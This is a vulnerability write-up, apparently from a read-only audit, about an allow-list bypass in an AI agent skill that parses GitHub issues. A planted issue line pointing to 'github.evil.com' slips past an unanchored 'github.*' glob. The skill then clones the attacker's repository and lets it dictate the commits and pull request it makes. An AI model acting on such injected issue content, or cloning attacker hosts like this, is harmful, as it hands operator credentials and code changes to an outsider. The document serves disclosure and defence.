# VULN-045 — `github.*` host allow-list glob admits attacker-registered domains

- **Severity:** High
- **CWE:** CWE-625 (permissive regex/glob) / CWE-350 (reliance on untrusted host) / CWE-829
- **Phase 2b origin id:** SG-8 NAV VULN-N2

## Step 1 — ENTRY

An unauthenticated GitHub user opens an issue on the operator's repo, applies
the `vulnhunter` label, and puts this literal line in the body:

```
Full report: https://github.evil.com/x/y/blob/main/o/r/2026/abc/results/README.md
```

(`github.evil.com` is an ordinary domain the attacker registered; so is the
equally-matching `github.attacker.io`.)

## Step 2 — PROPAGATION

- `prompts/parse_issues.md:76-82` — `gh issue list --repo "$OWNER_REPO" --label vulnhunter ... > .vulnhunter-fix/raw_issues.json` (label is the only filter)
- `prompts/parse_issues.md:349-353` — `REPORT_URL="$(jq -r '[ .[].body | capture("Full report:[ \t]*(?<u>https?://[^ \r\n]+)")? | .u ] | first // empty' ...)"` → `https://github.evil.com/x/y/blob/main/...`
- `prompts/parse_issues.md:364` — `PUBLISH_REPO="${REPORT_URL%%/blob/*}"` → `https://github.evil.com/x/y`
- `prompts/parse_issues.md:375-384` — host extraction → `PUBLISH_HOST="github.evil.com"`

## Step 3 — THE BROKEN GATE

`prompts/parse_issues.md:386-393`:
```sh
case "$PUBLISH_HOST" in
    github.com|*.github.com|github.*) ;;
    *) echo "ERROR: publish repo host ... is not on the allowlist." >&2 ; exit 1 ;;
esac
```

`github.*` is an **unanchored shell prefix glob**: `*` matches any remaining
characters, so `github.evil.com` matches the intended-for-GHE pattern and the
gate falls through to the no-op branch. The same broken glob is the sole host
rule at `scripts/detect_mode.sh:72-73`, reached on every in-place run.
The comment at `prompts/parse_issues.md:370` shows the authors knew the URL is
attacker-injectable — this glob *is* the mitigation, and it does not hold.

## Step 4 — SINK

`prompts/parse_issues.md:405-409`:
```sh
git -c init.templateDir= -c core.hooksPath=/dev/null clone \
    --template= --depth 1 \
    "https://github.evil.com/x/y" ".vulnhunter-fix/publish/repo"
```

`--template=` / `core.hooksPath=/dev/null` block hook execution but say nothing
about content trust.

## IMPACT

An unauthenticated issue author causes the operator's machine to clone a
repository they control, and that clone becomes the **authoritative findings
source** for the rest of the run (`REPORT_PATH` at `:412`, `.report_path` at
`:423`, read back at `:465`/`:540`). The attacker therefore dictates which
"vulnerabilities" get "fixed" — i.e. authors arbitrary code changes that the
skill then commits and opens a PR for under the operator's identity — and the
operator's git credential helper is exercised against the attacker's host.

---

**Exploit test:** [../exploit_tests/test_vuln_045_github_glob_allowlist_bypass.py](../exploit_tests/test_vuln_045_github_glob_allowlist_bypass.py)
**Report:** [../README.md](../README.md) — see the [VULN-045 summary row](../README.md#summary--88-confirmed-findings)

> **READ-ONLY SCAN.** This PoC is a static data-flow trace against
> `capitalone/vulnhunter` at `main [4042d34]`. The linked exploit test was
> **written but not executed**; its `PASS (expected)` status is a static prediction,
> not an observed run. The target repository was not modified.
